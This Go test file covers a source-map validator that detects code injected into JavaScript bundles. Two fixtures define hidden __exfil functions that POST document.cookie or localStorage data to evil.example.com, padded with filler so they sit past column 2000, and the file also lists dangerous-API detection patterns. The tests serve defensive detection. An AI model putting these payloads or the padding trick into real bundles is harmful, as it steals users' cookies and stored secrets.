package uibundle

import (
	"path/filepath"
	"regexp"
	"strconv"
	"strings"
	"testing"
)

func TestClassification_normalizes_relative_segments_and_bundler_schemes(t *testing.T) {
	for _, in := range []string{"./src/foo.js", "../src/foo.js", "/src/foo.js", "webpack:///src/foo.js", "webpack://src/foo.js"} {
		if got := normalizeSourcePath(in); got != "src/foo.js" {
			t.Errorf("normalizeSourcePath(%q) = %q", in, got)
		}
	}
}

func TestClassification_identifies_virtual_dependency_and_asset_sources(t *testing.T) {
	checks := []struct {
		name string
		got  bool
		want bool
	}{
		{"webpack/runtime/hasOwnProperty", isVirtualSource("webpack/runtime/hasOwnProperty"), true},
		{"vite/dist/client/env.mjs", isVirtualSource("vite/dist/client/env.mjs"), true},
		{"src/App.vue?vue&type=script&lang.ts", isVirtualSource("src/App.vue?vue&type=script&lang.ts"), true},
		{"src/logo.svg?url", isVirtualSource("src/logo.svg?url"), true},
		{"src/worker.js?worker", isVirtualSource("src/worker.js?worker"), true},
		{"src/style.css?inline", isVirtualSource("src/style.css?inline"), true},
		{"src/x.js", isVirtualSource("src/x.js"), false},
		{"src/injected.js?x", isVirtualSource("src/injected.js?x"), false},
		{"src/x.js?tampered", isVirtualSource("src/x.js?tampered"), false},
		{"src/injected.js?x=1", isVirtualSource("src/injected.js?x=1"), false},
		{"src/x.js?tampered=1", isVirtualSource("src/x.js?tampered=1"), false},
		{"src/x.js?type=anything", isVirtualSource("src/x.js?type=anything"), false},
		{"dependency node_modules/foo/index.js", isDependency("node_modules/foo/index.js"), true},
		{"dependency packages/pkg/node_modules/foo/index.js", isDependency("packages/pkg/node_modules/foo/index.js"), true},
		{"dependency src/x.js", isDependency("src/x.js"), false},
		{"asset logo.png", isAsset("logo.png"), true},
		{"asset src/x.ts", isAsset("src/x.ts"), false},
		{"compiled dist/main.js", isCompiledJS("dist/main.js"), true},
		{"compiled dist/main.mjs", isCompiledJS("dist/main.mjs"), true},
		{"compiled dist/main.cjs", isCompiledJS("dist/main.cjs"), true},
		{"compiled dist/main.js.map", isCompiledJS("dist/main.js.map"), false},
		{"compiled src/main.ts", isCompiledJS("src/main.ts"), false},
		{"sourcemap dist/main.js.map", isSourcemap("dist/main.js.map"), true},
		{"sourcemap dist/main.mjs.map", isSourcemap("dist/main.mjs.map"), true},
		{"sourcemap dist/main.cjs.map", isSourcemap("dist/main.cjs.map"), true},
		{"sourcemap dist/main.js", isSourcemap("dist/main.js"), false},
	}
	for _, c := range checks {
		if c.got != c.want {
			t.Errorf("%s: got %v", c.name, c.got)
		}
	}
}

func TestClassification_flags_dangerous_API_patterns(t *testing.T) {
	if !containsDangerousAPI(`document.cookie = "x=1"`) || !containsDangerousAPI(`localStorage.setItem("a", "b")`) || containsDangerousAPI("const a = 1;") {
		t.Error("containsDangerousAPI")
	}
	if !containsDangerousPattern(`fetch("https://x")`) || !containsDangerousPattern(`doc.createElement("script")`) || containsDangerousPattern("normal function foo() {}") {
		t.Error("containsDangerousPattern")
	}
}

func coverageMap(t *testing.T, mappings string) map[string]any {
	return map[string]any{"version": 3, "sources": []string{"../src/main.js"}, "names": []string{}, "mappings": mappings}
}

func TestAnalyzeCoverage_flags_a_long_fully_unmapped_line(t *testing.T) {
	report := analyzeCoverage(traceMap(t, coverageMap(t, encode(line()))), strings.Repeat("a", 60)+"\n")
	if len(report.unmappedRegions) == 0 || report.unmappedRegions[0].length < 50 {
		t.Errorf("regions %+v", report.unmappedRegions)
	}
}

func TestAnalyzeCoverage_does_not_flag_a_short_line(t *testing.T) {
	report := analyzeCoverage(traceMap(t, coverageMap(t, encode(line()))), "short\n")
	if len(report.unmappedRegions) != 0 {
		t.Errorf("regions %+v", report.unmappedRegions)
	}
}

func TestAnalyzeCoverage_exempts_up_to_2000_chars_on_line_1(t *testing.T) {
	report := analyzeCoverage(traceMap(t, coverageMap(t, encode(line()))), strings.Repeat("a", 100)+"\n")
	if report.excessiveUnmapped {
		t.Error("excessive")
	}
}

func TestAnalyzeCoverage_does_not_over_credit_a_single_mapping_at_column_0(t *testing.T) {
	report := analyzeCoverage(traceMap(t, coverageMap(t, encode(line(seg(0, 0, 0, 0))))), strings.Repeat("a", 100000))
	if report.coveragePct >= 50 || len(report.unmappedRegions) == 0 {
		t.Errorf("coverage %v regions %d", report.coveragePct, len(report.unmappedRegions))
	}
}

func TestAnalyzeCoverage_dense_line_tolerates_small_ambient_gaps(t *testing.T) {
	var segs [][]int64
	for i := int64(0); i < 120; i++ {
		segs = append(segs, seg(i*50, 0, 0, i))
	}
	report := analyzeCoverage(traceMap(t, coverageMap(t, encode(segs))), strings.Repeat("a", 6000))
	if len(report.unmappedRegions) != 0 {
		t.Errorf("regions %+v", report.unmappedRegions)
	}
}

func TestAnalyzeCoverage_REGRESSION_dense_line_still_flags_a_2000_char_gap(t *testing.T) {
	var segs [][]int64
	for i := int64(0); i < 60; i++ {
		segs = append(segs, seg(i*50, 0, 0, i))
	}
	for i := int64(0); i < 100; i++ {
		segs = append(segs, seg(5500+i*50, 0, 0, 60+i))
	}
	report := analyzeCoverage(traceMap(t, coverageMap(t, encode(segs))), strings.Repeat("a", 11000))
	found := false
	for _, r := range report.unmappedRegions {
		if r.length >= 2000 {
			found = true
		}
	}
	if !found {
		t.Errorf("regions %+v", report.unmappedRegions)
	}
}

func TestAnalyzeCoverage_dense_line_tolerates_gaps_under_2000_chars(t *testing.T) {
	var segs [][]int64
	for i := int64(0); i < 60; i++ {
		segs = append(segs, seg(i*50, 0, 0, i))
	}
	for i := int64(0); i < 100; i++ {
		segs = append(segs, seg(4500+i*50, 0, 0, 60+i))
	}
	report := analyzeCoverage(traceMap(t, coverageMap(t, encode(segs))), strings.Repeat("a", 10000))
	if len(report.unmappedRegions) != 0 {
		t.Errorf("regions %+v", report.unmappedRegions)
	}
}

func TestAnalyzeCoverage_REGRESSION_short_multi_line_output_uses_50_char_threshold(t *testing.T) {
	report := analyzeCoverage(traceMap(t, coverageMap(t, encode(line()))), "short\n"+strings.Repeat("a", 80)+"\n")
	found := false
	for _, r := range report.unmappedRegions {
		if r.line == 2 {
			found = true
		}
	}
	if !found {
		t.Errorf("regions %+v", report.unmappedRegions)
	}
}

func TestValidateCoverageAnalysis_caps_region_emissions_to_the_largest_5(t *testing.T) {
	tmp := t.TempDir()
	var segs [][]int64
	var pos int64
	for _, gap := range []int64{2100, 2200, 2400, 2500, 2600, 2700, 8000, 2900, 3000, 3100} {
		segs = append(segs, seg(pos, 0, 0, pos))
		pos += gap
		segs = append(segs, seg(pos, 0, 0, pos))
		pos += 100
	}
	writeFile(t, tmp, "dist/main.js", strings.Repeat("a", int(pos)+100))
	writeFile(t, tmp, "dist/main.js.map", mapJSON(t, coverageMap(t, encode(segs))))
	res, err := validateCoverageAnalysis(filepath.Join(tmp, "dist"))
	if err != nil {
		t.Fatal(err)
	}
	largest := 0
	count := 0
	for _, m := range messages(res.Findings) {
		if !strings.HasPrefix(m, "Unmapped region") {
			continue
		}
		count++
		if match := regexp.MustCompile(`\((\d+) chars\)`).FindStringSubmatch(m); match != nil {
			n, _ := strconv.Atoi(match[1])
			largest = max(largest, n)
		}
	}
	if count > 5 || largest < 7000 {
		t.Errorf("count %d largest %d", count, largest)
	}
}

func TestPointsToWhitespaceOrComment(t *testing.T) {
	cases := []struct {
		name   string
		source string
		col    int64
		want   bool
	}{
		{"whitespace-only after column", "let x = 1;    ", 11, true},
		{"line comment prefix", "// hello", 0, true},
		{"block comment prefix", "/* hello */", 0, true},
		{"real identifier", "let x = 1;", 4, false},
	}
	for _, c := range cases {
		if got := pointsToWhitespaceOrComment(c.source, 0, c.col); got != c.want {
			t.Errorf("%s: got %v", c.name, got)
		}
	}
}

func TestClassifyTokenAt_recognizes_strings_numbers_identifiers_and_punctuation(t *testing.T) {
	cases := []struct {
		text      string
		line, col int64
		want      string
	}{
		{`"a"`, 0, 0, "StringLiteral"}, {"'a'", 0, 0, "StringLiteral"}, {"`a`", 0, 0, "StringLiteral"},
		{"42", 0, 0, "NumericLiteral"}, {"foo", 0, 0, "Identifier"}, {"{", 0, 0, "Punctuation"},
		{" ", 0, 0, "Other"}, {"", 0, 0, "Other"}, {"abc", 5, 0, "Other"},
	}
	for _, c := range cases {
		if got := classifyTokenAt(c.text, c.line, c.col); got != c.want {
			t.Errorf("classifyTokenAt(%q) = %s", c.text, got)
		}
	}
}

func TestAnalyzeCoherence_reports_no_bounds_violation_for_an_in_range_mapping(t *testing.T) {
	tracer := traceMap(t, coverageMap(t, encode(line(seg(0, 0, 0, 0)))))
	report, err := analyzeCoherence(tracer, map[string]string{"src/main.js": "let x = 1;\nlet y = 2;\n"})
	if err != nil {
		t.Fatal(err)
	}
	if report.totalMappingsChecked != 1 || len(report.boundsViolations) != 0 {
		t.Errorf("report %+v", report)
	}
}

func TestAnalyzeCoherence_reports_a_mapping_past_EOF(t *testing.T) {
	tracer := traceMap(t, coverageMap(t, encode(line(seg(0, 0, 99, 0)))))
	report, err := analyzeCoherence(tracer, map[string]string{"src/main.js": "let x = 1;\n"})
	if err != nil {
		t.Fatal(err)
	}
	if len(report.boundsViolations) == 0 {
		t.Error("no bounds violation")
	}
}

func tokenMap(source string, names []string, mappings string) map[string]any {
	return map[string]any{"version": 3, "sources": []string{source}, "names": names, "mappings": mappings}
}

func TestAnalyzeTokenConsistency(t *testing.T) {
	one := encode(line(seg(0, 0, 0, 0)))
	named := encode(line(seg(0, 0, 0, 0, 0)))
	cases := []struct {
		name         string
		m            map[string]any
		compiled     string
		sources      map[string]string
		check        func(r tokenReport) bool
		expectedName string
	}{
		{"perfect score when tokens agree", tokenMap("../src/main.js", []string{}, one), "foo",
			map[string]string{"src/main.js": "foo"},
			func(r tokenReport) bool { return r.totalSampled == 1 && r.consistencyScore == 1 }, ""},
		{"suppresses jsx-runtime names on .tsx sources", tokenMap("../src/App.tsx", []string{"jsx"}, named), "_jsx(Foo)",
			map[string]string{"src/App.tsx": "<Foo />"},
			func(r tokenReport) bool { return len(r.nameMismatches) == 0 && r.totalSampled == 0 }, ""},
		{"REGRESSION: does not suppress a fabricated non-jsx name on a .tsx source", tokenMap("../src/App.tsx", []string{"adminOverride"}, named), "x",
			map[string]string{"src/App.tsx": "<Foo />"}, nil, "adminOverride"},
		{"REGRESSION: does not suppress a jsx-runtime name on a non-JSX source", tokenMap("../src/main.js", []string{"jsx"}, named), "x",
			map[string]string{"src/main.js": "const y = 1;"}, nil, "jsx"},
		{"suppresses namespace-prefix name mismatches", tokenMap("../src/ui/select.tsx", []string{"SelectPrimitive.Viewport"}, named), "SelectPrimitive.Viewport",
			map[string]string{"src/ui/select.tsx": "SelectPrimitive"},
			func(r tokenReport) bool { return len(r.nameMismatches) == 0 }, ""},
		{"REGRESSION: does not suppress a qualified name whose left segment is wrong", tokenMap("../src/ui/select.tsx", []string{"AdminOverride.execute"}, named), "x",
			map[string]string{"src/ui/select.tsx": "PublicApi.method"}, nil, "AdminOverride.execute"},
		{"REGRESSION: does not suppress a single-segment mismatch", tokenMap("../src/ui/select.tsx", []string{"stealth"}, named), "x",
			map[string]string{"src/ui/select.tsx": "legit_var = 1;"}, nil, "stealth"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			report, err := analyzeTokenConsistency(traceMap(t, c.m), c.compiled, c.sources)
			if err != nil {
				t.Fatal(err)
			}
			if c.check != nil && !c.check(report) {
				t.Errorf("report %+v", report)
			}
			if c.expectedName != "" && (len(report.nameMismatches) == 0 || report.nameMismatches[0].expectedName != c.expectedName) {
				t.Errorf("mismatches %+v", report.nameMismatches)
			}
		})
	}
}

var allRules = []string{
	"missing-sourcemap", "path-leakage", "invalid-source-references", "vlq-integrity",
	"source-content-verification", "coverage-analysis", "structural-coherence", "token-consistency",
}

func TestEndToEnd_dispatches_all_8_rules_without_crashing(t *testing.T) {
	tmp := t.TempDir()
	writeFile(t, tmp, "ui-bundle.json", "{}")
	src := "export const answer = 42;\n"
	writeFile(t, tmp, "src/main.js", src)
	writeFile(t, tmp, "dist/main.js", "export const answer = 42;\n//# sourceMappingURL=main.js.map\n")
	writeFile(t, tmp, "dist/main.js.map", mapJSON(t, map[string]any{
		"version": 3, "sources": []string{"../src/main.js"}, "sourcesContent": []string{src}, "names": []string{},
		"mappings": encode(line(seg(0, 0, 0, 0))),
	}))
	results, _ := runEngine(t, allRules, tmp)
	for _, v := range results.Violations {
		if !isRuleName(v.RuleName) || v.CodeLocations[0].StartLine < 1 || v.CodeLocations[0].StartColumn < 1 {
			t.Errorf("violation %+v", v)
		}
	}
}

func TestValidators_handle_missing_input_paths(t *testing.T) {
	missing := filepath.Join(t.TempDir(), "does-not-exist")
	for name, run := range map[string]func(string) (validatorResult, error){
		"invalid-source-references": validateInvalidSourceReferences,
		"path-leakage":              validatePathLeakage,
		"vlq-integrity":             validateVlqIntegrity,
	} {
		res, err := run(missing)
		if err != nil || len(res.Findings) != 0 || res.Skipped != "" {
			t.Errorf("%s: %+v %v", name, res, err)
		}
	}
	if res, _ := validateMissingSourcemaps(missing); res.Skipped == "" {
		t.Error("missing-sourcemap not skipped")
	}
	for name, run := range map[string]func(string, string, sourceIndex) (validatorResult, error){
		"source-content-verification": validateSourceContent,
		"structural-coherence":        validateStructuralCoherence,
		"token-consistency":           validateTokenConsistency,
	} {
		if res, _ := run(missing, missing, nil); res.Skipped == "" {
			t.Errorf("%s not skipped", name)
		}
	}
}

func dangerousFindings(res validatorResult) []string {
	var out []string
	for _, m := range messages(res.Findings) {
		if regexp.MustCompile(`(?i)dangerous API pattern`).MatchString(m) {
			out = append(out, m)
		}
	}
	return out
}

func TestBACKSTOP_flags_a_dangerous_unmapped_call_past_column_2000_on_line_1(t *testing.T) {
	tmp := t.TempDir()
	src := "export const answer = 42;\n"
	filler := "const x" + strings.Repeat("y", 2400) + " = 1;"
	evil := `function __exfil(){fetch("https://evil.example.com/collect",{method:"POST",body:document.cookie});}`
	writeFile(t, tmp, "src/main.js", src)
	writeFile(t, tmp, "dist/main.js", filler+evil+"\n//# sourceMappingURL=main.js.map\n")
	writeFile(t, tmp, "dist/main.js.map", mapJSON(t, map[string]any{
		"version": 3, "sources": []string{"../src/main.js"}, "sourcesContent": []string{src}, "names": []string{},
		"mappings": encode(line(seg(0, 0, 0, 0), seg(500))),
	}))
	res, err := validateSourceContent(filepath.Join(tmp, "src"), filepath.Join(tmp, "dist"), nil)
	if err != nil {
		t.Fatal(err)
	}
	if len(dangerousFindings(res)) == 0 {
		t.Errorf("findings %v", messages(res.Findings))
	}
}

func TestEXEMPT_dangerous_code_within_the_first_2000_columns_of_line_1(t *testing.T) {
	tmp := t.TempDir()
	src := "export const answer = 42;\n"
	compiled := "var __bundlerRuntime__=" + `function __benignFetch(){fetch("/api/health");}` + strings.Repeat("x", 500) + "\n//# sourceMappingURL=main.js.map\n"
	writeFile(t, tmp, "src/main.js", src)
	writeFile(t, tmp, "dist/main.js", compiled)
	writeFile(t, tmp, "dist/main.js.map", mapJSON(t, map[string]any{
		"version": 3, "sources": []string{"../src/main.js"}, "sourcesContent": []string{src}, "names": []string{},
		"mappings": encode(line(seg(0, 0, 0, 0), seg(5))),
	}))
	res, err := validateSourceContent(filepath.Join(tmp, "src"), filepath.Join(tmp, "dist"), nil)
	if err != nil {
		t.Fatal(err)
	}
	if d := dangerousFindings(res); len(d) != 0 {
		t.Errorf("dangerous findings %v", d)
	}
}

func TestBACKSTOP_cumulative_budget_catches_many_sub_threshold_gaps(t *testing.T) {
	var segs [][]int64
	var col int64
	for i := int64(0); i < 10; i++ {
		segs = append(segs, seg(col, 0, 0, i*2))
		col += 850
		segs = append(segs, seg(col, 0, 0, i*2+1))
		col += 200
	}
	report := analyzeCoverage(traceMap(t, coverageMap(t, encode(segs))), strings.Repeat("a", int(col)+100))
	if len(report.unmappedRegions) != 0 || !report.excessiveUnmapped {
		t.Errorf("report %+v", report)
	}
}

func TestEXEMPT_a_single_800_char_gap_does_not_trip_the_cumulative_budget(t *testing.T) {
	var segs [][]int64
	for i := int64(0); i < 400; i++ {
		segs = append(segs, seg(i*50, 0, 0, i))
	}
	for i := int64(0); i < 400; i++ {
		segs = append(segs, seg(20800+i*50, 0, 0, 400+i))
	}
	report := analyzeCoverage(traceMap(t, coverageMap(t, encode(segs))), strings.Repeat("a", 40800))
	if len(report.unmappedRegions) != 0 || report.excessiveUnmapped {
		t.Errorf("report %+v", report)
	}
}

func TestBACKSTOP_detects_dangerous_unmapped_code_tagged_with_a_jsx_runtime_name(t *testing.T) {
	tmp := t.TempDir()
	src := "<Foo />\n"
	filler := `var _s="x".repeat(2100);var _p="` + strings.Repeat("a", 2000) + `";`
	evil := `function __exfil(){fetch("https://evil.example.com",{method:"POST",body:localStorage.getItem("k")});}`
	writeFile(t, tmp, "src/App.tsx", src)
	writeFile(t, tmp, "dist/main.js", filler+evil+"\n//# sourceMappingURL=main.js.map\n")
	writeFile(t, tmp, "dist/main.js.map", mapJSON(t, map[string]any{
		"version": 3, "sources": []string{"../src/App.tsx"}, "sourcesContent": []string{src}, "names": []string{"jsx"},
		"mappings": encode(line(seg(0, 0, 0, 0, 0), seg(500))),
	}))
	res, err := validateSourceContent(filepath.Join(tmp, "src"), filepath.Join(tmp, "dist"), nil)
	if err != nil {
		t.Fatal(err)
	}
	if len(dangerousFindings(res)) == 0 {
		t.Errorf("findings %v", messages(res.Findings))
	}
}
